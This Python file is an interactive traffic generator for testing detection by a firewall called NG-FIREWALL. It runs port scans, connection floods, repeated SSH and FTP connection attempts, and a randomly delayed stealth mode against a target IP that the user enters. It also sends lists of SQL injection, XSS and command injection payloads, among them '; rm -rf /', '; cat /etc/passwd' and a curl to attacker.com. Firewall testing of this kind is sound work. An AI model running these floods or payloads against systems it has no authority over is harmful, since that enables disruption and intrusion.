"""
Advanced Real-Time Attack Simulator
Generate sophisticated attack patterns for testing NG-FIREWALL detection
"""

import socket
import time
import threading
import random
import sys
from datetime import datetime

class AttackSimulator:
    """Generate various network attacks for testing."""
    
    def __init__(self, target_ip="127.0.0.1", verbose=True):
        self.target_ip = target_ip
        self.verbose = verbose
        self.active = True
        self.attack_count = 0
    
    def log(self, message):
        """Print timestamped log message."""
        if self.verbose:
            timestamp = datetime.now().strftime("%H:%M:%S")
            print(f"[{timestamp}] {message}")
    
    # ========== PORT SCAN ATTACKS ==========
    
    def port_scan_fast(self, ports=range(1, 100), delay=0.05):
        """Fast port scan - many ports, quick succession."""
        self.log("🔴 ATTACK 1: Fast Port Scan")
        self.log(f"   Scanning {len(list(ports))} ports with {delay}s delay...")
        
        for port in ports:
            if not self.active:
                break
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.1)
                result = sock.connect_ex((self.target_ip, port))
                sock.close()
                if result == 0:
                    self.log(f"   ✓ Port {port} open")
                self.attack_count += 1
            except:
                pass
            time.sleep(delay)
        
        self.log("✅ Port scan complete")
        return self.attack_count
    
    def port_scan_slow(self, ports=range(1, 50), delay=0.5):
        """Slow port scan - fewer ports, longer interval (stealthy)."""
        self.log("🟡 ATTACK 2: Slow Port Scan (Stealthy)")
        self.log(f"   Scanning {len(list(ports))} ports with {delay}s delay...")
        
        for port in ports:
            if not self.active:
                break
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.2)
                result = sock.connect_ex((self.target_ip, port))
                sock.close()
                self.attack_count += 1
            except:
                pass
            time.sleep(delay)
        
        self.log("✅ Slow port scan complete")
        return self.attack_count
    
    # ========== DOS/DDOS ATTACKS ==========
    
    def dos_syn_flood(self, count=100, delay=0.01):
        """SYN flood - rapid connection attempts."""
        self.log("🔴 ATTACK 3: SYN Flood (DoS)")
        self.log(f"   Sending {count} SYN packets with {delay}s delay...")
        
        ports = [80, 443, 8080, 3306, 5432]
        
        for i in range(count):
            if not self.active:
                break
            try:
                port = random.choice(ports)
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.05)
                sock.connect_ex((self.target_ip, port))
                sock.close()
                self.attack_count += 1
                
                if (i + 1) % 25 == 0:
                    self.log(f"   Sent {i+1}/{count} packets...")
            except:
                pass
            time.sleep(delay)
        
        self.log("✅ SYN flood complete")
        return self.attack_count
    
    def dos_http_flood(self, count=50, delay=0.01):
        """HTTP flood - rapid HTTP requests (simulated)."""
        self.log("🔴 ATTACK 4: HTTP Flood (DoS)")
        self.log(f"   Sending {count} HTTP requests with {delay}s delay...")
        
        for i in range(count):
            if not self.active:
                break
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.1)
                sock.connect_ex((self.target_ip, 80))
                sock.close()
                self.attack_count += 1
                
                if (i + 1) % 10 == 0:
                    self.log(f"   Sent {i+1}/{count} requests...")
            except:
                pass
            time.sleep(delay)
        
        self.log("✅ HTTP flood complete")
        return self.attack_count
    
    # ========== BRUTE FORCE ATTACKS ==========
    
    def brute_force_ssh(self, attempts=30, delay=0.1):
        """SSH brute force - repeated login attempts."""
        self.log("🟡 ATTACK 5: SSH Brute Force")
        self.log(f"   Making {attempts} SSH connection attempts with {delay}s delay...")
        
        for i in range(attempts):
            if not self.active:
                break
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.1)
                sock.connect_ex((self.target_ip, 22))  # SSH port
                sock.close()
                self.attack_count += 1
                
                if (i + 1) % 10 == 0:
                    self.log(f"   Attempt {i+1}/{attempts}...")
            except:
                pass
            time.sleep(delay)
        
        self.log("✅ SSH brute force complete")
        return self.attack_count
    
    def brute_force_ftp(self, attempts=30, delay=0.1):
        """FTP brute force - repeated FTP connection attempts."""
        self.log("🟡 ATTACK 6: FTP Brute Force")
        self.log(f"   Making {attempts} FTP connection attempts with {delay}s delay...")
        
        for i in range(attempts):
            if not self.active:
                break
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.1)
                sock.connect_ex((self.target_ip, 21))  # FTP port
                sock.close()
                self.attack_count += 1
                
                if (i + 1) % 10 == 0:
                    self.log(f"   Attempt {i+1}/{attempts}...")
            except:
                pass
            time.sleep(delay)
        
        self.log("✅ FTP brute force complete")
        return self.attack_count
    
    # ========== MIXED/ADVANCED ATTACKS ==========
    
    def multi_vector_attack(self, duration=30):
        """Multiple attack vectors simultaneously."""
        self.log("🔴 ATTACK 7: Multi-Vector Attack")
        self.log(f"   Running for {duration} seconds...")
        
        start_time = time.time()
        
        # Create threads for different attacks
        threads = [
            threading.Thread(
                target=self.dos_syn_flood, 
                kwargs={'count': 200, 'delay': 0.01},
                daemon=True
            ),
            threading.Thread(
                target=self.port_scan_fast,
                kwargs={'ports': range(1, 100), 'delay': 0.02},
                daemon=True
            ),
        ]
        
        for thread in threads:
            thread.start()
        
        # Run for specified duration
        while time.time() - start_time < duration and self.active:
            time.sleep(1)
        
        for thread in threads:
            thread.join(timeout=1)
        
        self.log("✅ Multi-vector attack complete")
        return self.attack_count
    
    def slow_and_low_attack(self, duration=60):
        """Slow attack - hard to detect, mimics normal traffic."""
        self.log("🟡 ATTACK 8: Slow & Low Attack (Stealth)")
        self.log(f"   Running stealthy attack for {duration} seconds...")
        
        start_time = time.time()
        ports = [80, 443, 8080, 22, 21]
        
        while time.time() - start_time < duration and self.active:
            try:
                port = random.choice(ports)
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.1)
                sock.connect_ex((self.target_ip, port))
                sock.close()
                self.attack_count += 1
            except:
                pass
            
            # Random delay to avoid pattern detection
            time.sleep(random.uniform(0.5, 2.0))
        
        self.log("✅ Slow & low attack complete")
        return self.attack_count
    
    # ========== PAYLOAD-BASED ATTACKS ==========
    
    def sql_injection_attack(self, count=20, delay=0.1):
        """SQL Injection attack - send malicious SQL payloads."""
        self.log("🔴 ATTACK 9: SQL Injection")
        self.log(f"   Sending {count} SQL injection payloads with {delay}s delay...")
        
        sql_payloads = [
            "' OR '1'='1",
            "'; DROP TABLE users; --",
            "' UNION SELECT * FROM admin --",
            "1' AND '1'='1",
            "admin' --",
            "' OR 1=1 --",
            "'; DELETE FROM users; --",
            "' OR 'a'='a",
        ]
        
        for i in range(count):
            if not self.active:
                break
            try:
                # Simulate sending SQL injection payload to database port
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.1)
                
                # Try common database ports
                db_ports = [3306, 5432, 1433, 27017]  # MySQL, PostgreSQL, MSSQL, MongoDB
                port = random.choice(db_ports)
                
                sock.connect_ex((self.target_ip, port))
                
                # Send payload
                payload = random.choice(sql_payloads)
                try:
                    sock.sendall(payload.encode())
                except:
                    pass
                
                sock.close()
                self.attack_count += 1
                
                if (i + 1) % 5 == 0:
                    self.log(f"   Sent {i+1}/{count} payloads...")
            except:
                pass
            time.sleep(delay)
        
        self.log("✅ SQL injection attack complete")
        return self.attack_count
    
    def xss_attack(self, count=15, delay=0.1):
        """XSS (Cross-Site Scripting) attack - send malicious scripts."""
        self.log("🔴 ATTACK 10: XSS (Cross-Site Scripting)")
        self.log(f"   Sending {count} XSS payloads with {delay}s delay...")
        
        xss_payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg onload=alert('XSS')>",
            "';alert('XSS');//",
            "<iframe src='javascript:alert(\"XSS\")'></iframe>",
            "<body onload=alert('XSS')>",
            "<input onfocus=alert('XSS') autofocus>",
        ]
        
        for i in range(count):
            if not self.active:
                break
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.1)
                sock.connect_ex((self.target_ip, 80))  # Web server port
                
                payload = random.choice(xss_payloads)
                try:
                    sock.sendall(payload.encode())
                except:
                    pass
                
                sock.close()
                self.attack_count += 1
                
                if (i + 1) % 5 == 0:
                    self.log(f"   Sent {i+1}/{count} payloads...")
            except:
                pass
            time.sleep(delay)
        
        self.log("✅ XSS attack complete")
        return self.attack_count
    
    def command_injection_attack(self, count=15, delay=0.1):
        """Command Injection attack - send malicious OS commands."""
        self.log("🔴 ATTACK 11: Command Injection")
        self.log(f"   Sending {count} command injection payloads with {delay}s delay...")
        
        cmd_payloads = [
            "; cat /etc/passwd",
            "| whoami",
            "; rm -rf /",
            "& ipconfig",
            "; nc -l -p 4444",
            "| nslookup attacker.com",
            "; curl http://attacker.com/malware",
        ]
        
        for i in range(count):
            if not self.active:
                break
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.1)
                sock.connect_ex((self.target_ip, 80))
                
                payload = random.choice(cmd_payloads)
                try:
                    sock.sendall(payload.encode())
                except:
                    pass
                
                sock.close()
                self.attack_count += 1
                
                if (i + 1) % 5 == 0:
                    self.log(f"   Sent {i+1}/{count} payloads...")
            except:
                pass
            time.sleep(delay)
        
        self.log("✅ Command injection attack complete")
        return self.attack_count
    
    def malware_signature_attack(self, count=10, delay=0.15):
        """Malware Signature attack - send traffic with known malware patterns."""
        self.log("🔴 ATTACK 12: Malware Signature Detection")
        self.log(f"   Sending {count} malware-pattern payloads with {delay}s delay...")
        
        # Simulate malware-like patterns
        malware_patterns = [
            b"\x4d\x5a\x90\x00",  # MZ header (executable)
            b"This program cannot be run",
            b"CreateRemoteThread",
            b"WinExec",
            b"GetProcAddress",
        ]
        
        for i in range(count):
            if not self.active:
                break
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.1)
                sock.connect_ex((self.target_ip, 80))
                
                pattern = random.choice(malware_patterns)
                try:
                    sock.sendall(pattern)
                except:
                    pass
                
                sock.close()
                self.attack_count += 1
                
                if (i + 1) % 5 == 0:
                    self.log(f"   Sent {i+1}/{count} patterns...")
            except:
                pass
            time.sleep(delay)
        
        self.log("✅ Malware signature attack complete")
        return self.attack_count
    
    def data_exfiltration_attack(self, duration=30):
        """Data Exfiltration attack - simulate unauthorized data transfer."""
        self.log("🔴 ATTACK 13: Data Exfiltration (High-Volume Outbound)")
        self.log(f"   Simulating data exfiltration for {duration} seconds...")
        
        start_time = time.time()
        
        while time.time() - start_time < duration and self.active:
            try:
                # Simulate large outbound transfers to suspicious IPs
                for i in range(10):
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(0.05)
                    
                    # Random high ports to suggest data tunnel
                    port = random.randint(50000, 65000)
                    sock.connect_ex((self.target_ip, port))
                    
                    # Send large amount of data
                    try:
                        sock.sendall(b"x" * random.randint(10000, 50000))
                    except:
                        pass
                    
                    sock.close()
                    self.attack_count += 1
            except:
                pass
            
            time.sleep(0.5)
        
        self.log("✅ Data exfiltration attack complete")
        return self.attack_count
    
    # ========== TEST SEQUENCE ==========
    
    def run_all_attacks(self, delay_between=3):
        """Run all attack types in sequence."""
        self.log("=" * 70)
        self.log("STARTING COMPREHENSIVE ATTACK SIMULATION - ALL 13 ATTACK TYPES")
        self.log("=" * 70)
        self.log(f"Target: {self.target_ip}")
        self.log(f"Make sure GUI is monitoring on another terminal!")
        time.sleep(2)
        
        try:
            # Network Reconnaissance Attacks
            self.log("\n>>> PHASE 1: RECONNAISSANCE ATTACKS")
            self.port_scan_fast(ports=range(1, 101), delay=0.02)
            self.log(f"Waiting {delay_between}s before next attack...")
            time.sleep(delay_between)
            
            self.port_scan_slow(ports=range(101, 151), delay=0.3)
            self.log(f"Waiting {delay_between}s before next attack...")
            time.sleep(delay_between)
            
            # DoS Attacks
            self.log("\n>>> PHASE 2: DENIAL OF SERVICE ATTACKS")
            self.dos_syn_flood(count=75, delay=0.01)
            self.log(f"Waiting {delay_between}s before next attack...")
            time.sleep(delay_between)
            
            self.dos_http_flood(count=50, delay=0.01)
            self.log(f"Waiting {delay_between}s before next attack...")
            time.sleep(delay_between)
            
            # Brute Force Attacks
            self.log("\n>>> PHASE 3: BRUTE FORCE ATTACKS")
            self.brute_force_ssh(attempts=30, delay=0.1)
            self.log(f"Waiting {delay_between}s before next attack...")
            time.sleep(delay_between)
            
            self.brute_force_ftp(attempts=30, delay=0.1)
            self.log(f"Waiting {delay_between}s before next attack...")
            time.sleep(delay_between)
            
            # Advanced Attacks
            self.log("\n>>> PHASE 4: ADVANCED ATTACKS")
            self.multi_vector_attack(duration=20)
            self.log(f"Waiting {delay_between}s before next attack...")
            time.sleep(delay_between)
            
            # Payload-Based Attacks
            self.log("\n>>> PHASE 5: PAYLOAD & INJECTION ATTACKS")
            self.sql_injection_attack(count=20, delay=0.1)
            self.log(f"Waiting {delay_between}s before next attack...")
            time.sleep(delay_between)
            
            self.xss_attack(count=15, delay=0.1)
            self.log(f"Waiting {delay_between}s before next attack...")
            time.sleep(delay_between)
            
            self.command_injection_attack(count=15, delay=0.1)
            self.log(f"Waiting {delay_between}s before next attack...")
            time.sleep(delay_between)
            
            # Malware Patterns
            self.log("\n>>> PHASE 6: MALWARE & DATA EXFILTRATION")
            self.malware_signature_attack(count=10, delay=0.15)
            self.log(f"Waiting {delay_between}s before next attack...")
            time.sleep(delay_between)
            
            self.data_exfiltration_attack(duration=20)
            
            # Stealth Attacks
            self.log("\n>>> PHASE 7: STEALTH ATTACKS")
            self.slow_and_low_attack(duration=30)
            
        except KeyboardInterrupt:
            self.log("\n⛔ Attack simulation interrupted by user")
        
        self.log("\n" + "=" * 70)
        self.log("ATTACK SIMULATION COMPLETE - ALL 13 ATTACKS EXECUTED")
        self.log("=" * 70)
        self.log(f"Total packets/connections generated: {self.attack_count}")
        self.log("\nCheck the GUI for detected attacks!")
        self.log("You should see multiple threat detections across all attack categories")

def main():
    """Main function."""
    print("\n" + "=" * 70)
    print("  ADVANCED ATTACK SIMULATOR FOR NG-FIREWALL")
    print("=" * 70)
    print("\nIMPORTANT:")
    print("   1. Make sure NG-FIREWALL GUI is running and monitoring is ON")
    print("   2. This simulates attacks on the target IP")
    print("   3. Only use on your own network for testing")
    print("   4. Run as Administrator for best results")
    
    # Get target IP
    target = input("\nEnter target IP (default: 127.0.0.1): ").strip()
    if not target:
        target = "127.0.0.1"
    
    # Show attack menu
    print("\n" + "=" * 70)
    print("SELECT ATTACK TYPE:")
    print("=" * 70)
    print("""
NETWORK RECONNAISSANCE ATTACKS:
1. [RED] Fast Port Scan (quick, aggressive)
2. [YELLOW] Slow Port Scan (stealthy)

DENIAL OF SERVICE ATTACKS:
3. [RED] SYN Flood DoS Attack
4. [RED] HTTP Flood DoS Attack

BRUTE FORCE ATTACKS:
5. [YELLOW] SSH Brute Force
6. [YELLOW] FTP Brute Force

ADVANCED ATTACKS:
7. [RED] Multi-Vector Attack (simultaneous attacks)

PAYLOAD & INJECTION ATTACKS:
8. [RED] SQL Injection
9. [RED] XSS (Cross-Site Scripting)
10. [RED] Command Injection

MALWARE & DATA ATTACKS:
11. [RED] Malware Signature Detection
12. [RED] Data Exfiltration (High-Volume)

STEALTH ATTACKS:
13. [YELLOW] Slow & Low Attack (hard to detect)

FULL DEMO:
14. [RED] RUN ALL 13 ATTACKS (comprehensive test)
0. Exit
    """)
    
    choice = input("Select attack (0-14): ").strip()
    
    if choice == "0":
        print("✅ Exiting...")
        return
    
    # Confirm before starting
    print("\n" + "!" * 70)
    input("Press Enter to START ATTACK SIMULATION (Ctrl+C to cancel)...\n")
    
    simulator = AttackSimulator(target_ip=target, verbose=True)
    
    try:
        if choice == "1":
            simulator.port_scan_fast()
        elif choice == "2":
            simulator.port_scan_slow()
        elif choice == "3":
            simulator.dos_syn_flood()
        elif choice == "4":
            simulator.dos_http_flood()
        elif choice == "5":
            simulator.brute_force_ssh()
        elif choice == "6":
            simulator.brute_force_ftp()
        elif choice == "7":
            simulator.multi_vector_attack(duration=30)
        elif choice == "8":
            simulator.sql_injection_attack(count=20)
        elif choice == "9":
            simulator.xss_attack(count=15)
        elif choice == "10":
            simulator.command_injection_attack(count=15)
        elif choice == "11":
            simulator.malware_signature_attack(count=10)
        elif choice == "12":
            simulator.data_exfiltration_attack(duration=30)
        elif choice == "13":
            simulator.slow_and_low_attack(duration=60)
        elif choice == "14":
            simulator.run_all_attacks()
        else:
            print("❌ Invalid choice")
            return
    
    except KeyboardInterrupt:
        print("\n⛔ Simulation interrupted")
    except Exception as e:
        print(f"❌ Error: {e}")
    
    print("\n✅ Done! Check the GUI for detected attacks.")

if __name__ == "__main__":
    main()
